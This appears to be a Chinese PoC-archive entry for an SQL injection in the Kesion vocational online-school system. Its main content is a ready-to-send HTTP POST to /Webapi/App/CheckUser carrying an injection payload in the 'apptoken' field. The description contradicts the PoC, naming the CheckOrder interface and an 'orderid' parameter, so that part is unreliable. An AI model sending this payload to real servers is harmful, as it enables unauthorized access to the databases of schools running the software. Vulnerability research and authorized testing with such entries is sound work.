---
title: 科汛软件有限公司 科汛新职教网校系统 /Webapi/App/CheckUser SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 科汛新职教网校系统
published: '2025-10-17'
poc: Public
language: http
source: https://gobysec.net/updates#KESION
biupoc_url: https://poc.biu.life/ti/bfVlo4h0mUT1QbBCqljXa3zNxIqsu6i9buwSR3UzAhTp4cDTqnfwQM9yj1A4bW-XYJav1AjpIJtarnRsRI3ZgyNg0d0USNtX_pvIFdej2aHaPOdI0-3K_YLDbJnzzj9tmW1PwE275WNTByc6ZD-htQszzJZBHA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E6%B1%9B/%E7%A7%91%E6%B1%9B%E6%96%B0%E8%81%8C%E6%95%99%E7%BD%91%E6%A0%A1%E7%B3%BB%E7%BB%9FCheckOrder%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/user_hs/article/details/144820920
- https://cn-sec.com/archives/3568009.html
- https://cn-sec.com/archives/3561887.html
- https://www.kesion.com/product_log/
- https://www.kesion.com/edu_news/115583.html
- https://avd.aliyun.com/detail?id=AVD-2021-699481
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 科汛软件有限公司 科汛新职教网校系统 /Webapi/App/CheckUser SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bfVlo4h0mUT1QbBCqljXa3zNxIqsu6i9buwSR3UzAhTp4cDTqnfwQM9yj1A4bW-XYJav1AjpIJtarnRsRI3ZgyNg0d0USNtX_pvIFdej2aHaPOdI0-3K_YLDbJnzzj9tmW1PwE275WNTByc6ZD-htQszzJZBHA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：科汛新职教网校系统
- **收录日期**：2025-10-17
- **PoC 状态**：Public

## 描述

CheckOrder接口对用户输入的&nbsp;orderid参数未做严格的安全过滤和校验，攻击者可以提交恶意的SQL代码（Payload）作为参数的一部分，这些代码被直接拼接到SQL语句中执行，从而破坏原有查询逻辑，并执行攻击者设定的恶意操作

## PoC

```http
POST /Webapi/App/CheckUser HTTP/1.1
Host: 
Accept: application/json, text/javascript, */*; q=0.01
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 70
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
X-Requested-With: XMLHttpRequest

{
    "userid": "-12345",
    "apptoken": "1'and 1=1/@@version--"
}
```

独立文件：[`pocs/2025/2025_科汛软件有限公司-科汛新职教网校系统-webapi-app-checkuser-sql-注入漏洞.http`](../../pocs/2025/2025_科汛软件有限公司-科汛新职教网校系统-webapi-app-checkuser-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#KESION
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E6%B1%9B/%E7%A7%91%E6%B1%9B%E6%96%B0%E8%81%8C%E6%95%99%E7%BD%91%E6%A0%A1%E7%B3%BB%E7%BB%9FCheckOrder%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/user_hs/article/details/144820920
- https://cn-sec.com/archives/3568009.html
- https://cn-sec.com/archives/3561887.html
- https://www.kesion.com/product_log/
- https://www.kesion.com/edu_news/115583.html
- https://avd.aliyun.com/detail?id=AVD-2021-699481
- https://zhuanlan.zhihu.com/p/1932214870562047555
